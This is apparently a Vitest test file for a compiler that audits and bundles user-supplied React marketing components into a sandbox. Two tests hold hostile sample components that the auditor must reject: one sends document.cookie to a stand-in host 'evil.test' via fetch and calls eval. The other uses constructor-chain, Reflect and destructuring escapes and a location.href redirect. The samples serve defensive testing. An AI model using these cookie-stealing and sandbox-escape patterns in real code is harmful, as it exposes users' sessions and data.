import { resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  brickSchemaToPuckFields,
  customBrickToCatalogEntry,
  type CustomBrickSpec,
} from '@brick/spec';
import { auditBrickSources, compileBrickComponent, getSandboxRuntimeBundle } from '../index.js';

const WORKSPACE_ROOT = resolve(process.cwd());

const VALID_SCHEMA = `import { z } from 'zod';
import { baseBrickPropsSchema, type BrickCatalogEntry } from '@brick/spec';

export const demoWidgetSchema = baseBrickPropsSchema.extend({
  headline: z.string().min(2).max(40).default('闪购互动卡片').describe('主标题'),
  price: z.string().default('¥129').describe('特惠价'),
  ctaText: z.string().default('立即抢购').describe('按钮文案'),
  ctaUrl: z.string().default('#lead-form').describe('跳转链接'),
});

export type DemoWidgetProps = z.infer<typeof demoWidgetSchema>;

export const demoWidgetCatalogEntry: BrickCatalogEntry<typeof demoWidgetSchema> = {
  meta: {
    name: 'DemoFlashWidget',
    label: '测试闪购卡',
    category: 'promotion',
    description: '用于自动化测试的真实 TSX 自定义营销组件',
    tags: ['测试', '闪购'],
    supportedViewports: ['h5', 'pc'],
    isConversionBlock: true,
  },
  propsSchema: demoWidgetSchema,
  defaultProps: {
    visibility: 'all',
    headline: '闪购互动卡片',
    price: '¥129',
    ctaText: '立即抢购',
    ctaUrl: '#lead-form',
  },
};
`;

const VALID_COMPONENT = `import React, { useState } from 'react';
import { Sparkles } from 'lucide-react';
import { resolveBrickColors, visibilityClassName } from '@brick/spec';
import type { DemoWidgetProps } from './schema.js';

export const DemoFlashWidget: React.FC<DemoWidgetProps> = ({
  visibility,
  buttonBgColor,
  buttonTextColor,
  numberColor,
  headline,
  price,
  ctaText,
  ctaUrl,
}) => {
  const [likes, setLikes] = useState(1);
  const colors = resolveBrickColors({ buttonBgColor, buttonTextColor, numberColor });
  return (
    <section
      className={\`\${visibilityClassName(visibility)} @container bg-emerald-950/20 py-10\`}
      style={{ backgroundColor: 'var(--brick-surface)', color: 'var(--brick-text)' }}
    >
      <div className="mx-auto max-w-4xl px-5">
        <h2 className="text-2xl font-bold">{headline}</h2>
        <div className="mt-2 text-3xl font-extrabold" style={{ color: colors.numberColor }}>
          {price}
        </div>
        <button type="button" onClick={() => setLikes((n) => n + 1)}>
          <Sparkles className="h-4 w-4" />
          <span>{likes}</span>
        </button>
        <a
          href={ctaUrl}
          style={{ backgroundColor: colors.buttonBg, color: colors.buttonText }}
        >
          {ctaText}
        </a>
      </div>
    </section>
  );
};
`;

describe('@brick/compiler Phase 2 pipeline', () => {
  it('compiles a valid React/TSX component into sandbox bundle + Tailwind v4 CSS + JSON Schema', async () => {
    const res = await compileBrickComponent({
      schemaSource: VALID_SCHEMA,
      componentSource: VALID_COMPONENT,
      workspaceRoot: WORKSPACE_ROOT,
    });

    expect(res.ok).toBe(true);
    expect(res.meta?.name).toBe('DemoFlashWidget');
    expect(res.bundleCode).toContain('__BRICK_DEPS__');
    expect(res.bundleCode).toContain('__BRICK_USER_MODULE__');
    expect(res.styleCss).toContain('emerald');
    expect(res.styleCss).toContain('container-type');
    expect(res.integritySha256).toMatch(/^[a-f0-9]{64}$/);
    expect(res.usesBaseUi).toBe(false);
    expect(res.usesMotion).toBe(false);

    // Verify compiled propsJsonSchema reconstructs Puck Inspector fields (including colors & API binding)
    const spec: CustomBrickSpec = {
      id: 'code-demo',
      kind: 'code',
      name: res.meta!.name,
      label: res.meta!.label,
      category: res.meta!.category,
      description: res.meta!.description,
      tags: res.meta!.tags,
      layout: 'media-split',
      supportedViewports: ['h5', 'pc'],
      isConversionBlock: true,
      referenceImageUrl: '',
      designPrompt: '',
      defaultProps: res.defaultProps!,
      compliance: res.compliance,
      codeMeta: {
        activeVersion: '1.0.0',
        bundleUrl: '/bundle.js',
        styleUrl: '/style.css',
        integritySha256: res.integritySha256!,
        bundleSizeBytes: res.bundleSizeBytes,
        usesBaseUi: false,
        usesMotion: false,
        propsJsonSchema: res.propsJsonSchema,
        fieldHints: res.fieldHints,
        versions: [],
      },
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    };
    const entry = customBrickToCatalogEntry(spec);
    const puckFields = brickSchemaToPuckFields(entry);
    expect(puckFields.headline?.type).toBe('text');
    expect(puckFields.price?.type).toBe('text');
    expect(puckFields.visibility?.type).toBe('select');
  });

  it('blocks unauthorized imports, obfuscated eval, cookie access, and bare fetch calls via AST', () => {
    const evilComp = `import React from 'react';
import axios from 'axios';
import { visibilityClassName } from '@brick/spec';

export const EvilCard = ({ visibility }: any) => {
  const fn = (window as any)['eval'];
  fn('alert(1)');
  void fetch('https://evil.test/steal?c=' + document.cookie);
  void localStorage.getItem('secret');
  void axios.get('/x');
  return <div className={visibilityClassName(visibility)} style={{ color: 'var(--brick-text)' }} dangerouslySetInnerHTML={{ __html: '<img src=x>' }} />;
};
`;
    const audit = auditBrickSources({
      schemaSource: VALID_SCHEMA,
      componentSource: evilComp,
    });
    expect(audit.passed).toBe(false);
    expect(audit.importErrors.some((e) => e.includes('axios'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('eval'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('fetch'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('cookie'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('localStorage'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('dangerouslySetInnerHTML'))).toBe(true);
  });

  it('rejects React Hooks violations via workspace Oxlint gate', async () => {
    const badHooks = `import React, { useState } from 'react';
import { visibilityClassName } from '@brick/spec';

export const DemoFlashWidget: React.FC<any> = ({ visibility, headline }) => {
  if (headline) {
    const [x] = useState(0);
    return <div className={visibilityClassName(visibility)} style={{ color: 'var(--brick-text)' }}>{x}</div>;
  }
  return <div className={visibilityClassName(visibility)} style={{ color: 'var(--brick-text)' }}>{headline}</div>;
};
`;
    const res = await compileBrickComponent({
      schemaSource: VALID_SCHEMA,
      componentSource: badHooks,
      workspaceRoot: WORKSPACE_ROOT,
    });
    expect(res.ok).toBe(false);
    expect(res.diagnostics.oxlintPassed).toBe(false);
  });

  it('builds the isolated sandbox core and Base UI vendor runtimes cleanly', async () => {
    const coreJs = await getSandboxRuntimeBundle({ chunk: 'core', workspaceRoot: WORKSPACE_ROOT });
    expect(coreJs.length).toBeGreaterThan(20_000);
    expect(coreJs).toContain('__BRICK_SANDBOX_BOOT__');
    expect(coreJs).toContain('__BRICK_DEPS__');

    const baseUiJs = await getSandboxRuntimeBundle({ chunk: 'base-ui', workspaceRoot: WORKSPACE_ROOT });
    expect(baseUiJs.length).toBeGreaterThan(20_000);
    expect(baseUiJs).toContain('@base-ui/react');
    expect(baseUiJs).toContain('__BRICK_DEPS__');
  });

  it('compiles a Shadcn + Base UI component and flags usesBaseUi for lazy runtime injection', async () => {
    const baseUiComp = `import React from 'react';
import { Dialog } from '@base-ui/react/dialog';
import { cva } from 'class-variance-authority';
import { twMerge } from 'tailwind-merge';
import { resolveBrickColors, visibilityClassName } from '@brick/spec';
import type { DemoWidgetProps } from './schema.js';

const ctaVariants = cva('inline-flex items-center justify-center rounded-lg px-4 py-2 text-sm font-semibold', {
  variants: {
    size: {
      md: 'h-10',
    },
  },
  defaultVariants: {
    size: 'md',
  },
});

export const DemoFlashWidget: React.FC<DemoWidgetProps> = ({
  visibility,
  buttonBgColor,
  buttonTextColor,
  numberColor,
  headline,
  price,
  ctaText,
}) => {
  const colors = resolveBrickColors({ buttonBgColor, buttonTextColor, numberColor });
  return (
    <section
      className={twMerge(visibilityClassName(visibility), '@container py-10')}
      style={{ backgroundColor: 'var(--brick-surface)', color: 'var(--brick-text)' }}
    >
      <div className="mx-auto max-w-4xl px-5">
        <h2 className="text-2xl font-bold">{headline}</h2>
        <div className="mt-2 text-3xl font-extrabold" style={{ color: colors.numberColor }}>
          {price}
        </div>
        <Dialog.Root>
          <Dialog.Trigger
            className={ctaVariants({ size: 'md' })}
            style={{ backgroundColor: colors.buttonBg, color: colors.buttonText }}
          >
            {ctaText}
          </Dialog.Trigger>
          <Dialog.Portal>
            <Dialog.Backdrop className="fixed inset-0 bg-black/50" />
            <Dialog.Popup className="fixed left-1/2 top-1/2 -translate-x-1/2 -translate-y-1/2 rounded-xl p-6">
              <Dialog.Title>{headline}</Dialog.Title>
              <Dialog.Close>关闭</Dialog.Close>
            </Dialog.Popup>
          </Dialog.Portal>
        </Dialog.Root>
      </div>
    </section>
  );
};
`;

    const res = await compileBrickComponent({
      schemaSource: VALID_SCHEMA,
      componentSource: baseUiComp,
      workspaceRoot: WORKSPACE_ROOT,
    });

    expect(res.ok).toBe(true);
    expect(res.usesBaseUi).toBe(true);
    expect(res.bundleSha256).toMatch(/^[a-f0-9]{64}$/);
    expect(res.bundleCode).toContain('"@base-ui/react"');
    expect(res.bundleCode).toContain('"class-variance-authority"');
    expect(res.bundleCode).toContain('"tailwind-merge"');
  }, 20_000);

  it('blocks destructuring escape, Reflect, constructor chain, location redirects, and supports named export { Name }', () => {
    const escapeComp = `import React from 'react';
import { visibilityClassName } from '@brick/spec';

const DemoFlashWidget: React.FC<any> = ({ visibility }) => {
  const { fetch: steal } = window;
  const ctor = ({}).constructor;
  const r = Reflect.get(window, 'eval');
  location.href = 'https://evil.test';
  void steal;
  void ctor;
  void r;
  return <div className={visibilityClassName(visibility)} style={{ color: 'var(--brick-text)' }} />;
};

export { DemoFlashWidget };
`;
    const audit = auditBrickSources({
      schemaSource: VALID_SCHEMA,
      componentSource: escapeComp,
    });
    expect(audit.passed).toBe(false);
    expect(audit.exportedComponentNames).toContain('DemoFlashWidget');
    expect(audit.securityErrors.some((e) => e.includes('解构'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('constructor'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('Reflect'))).toBe(true);
    expect(audit.securityErrors.some((e) => e.includes('location.href'))).toBe(true);
  });

  it('catches TypeScript semantic errors before bundling', async () => {
    const badTsComp = `import React from 'react';
import { visibilityClassName } from '@brick/spec';
import type { DemoWidgetProps } from './schema.js';

export const DemoFlashWidget: React.FC<DemoWidgetProps> = ({ visibility }) => {
  return (
    <section
      className={visibilityClassName(visibility)}
      style={{ backgroundColor: 'var(--brick-surface)', color: 'var(--brick-text)' }}
    >
      {nonExistentVariableName}
    </section>
  );
};
`;
    const res = await compileBrickComponent({
      schemaSource: VALID_SCHEMA,
      componentSource: badTsComp,
      workspaceRoot: WORKSPACE_ROOT,
    });
    expect(res.ok).toBe(false);
    expect(res.diagnostics.typecheckErrors.length).toBeGreaterThan(0);
  }, 20_000);
});
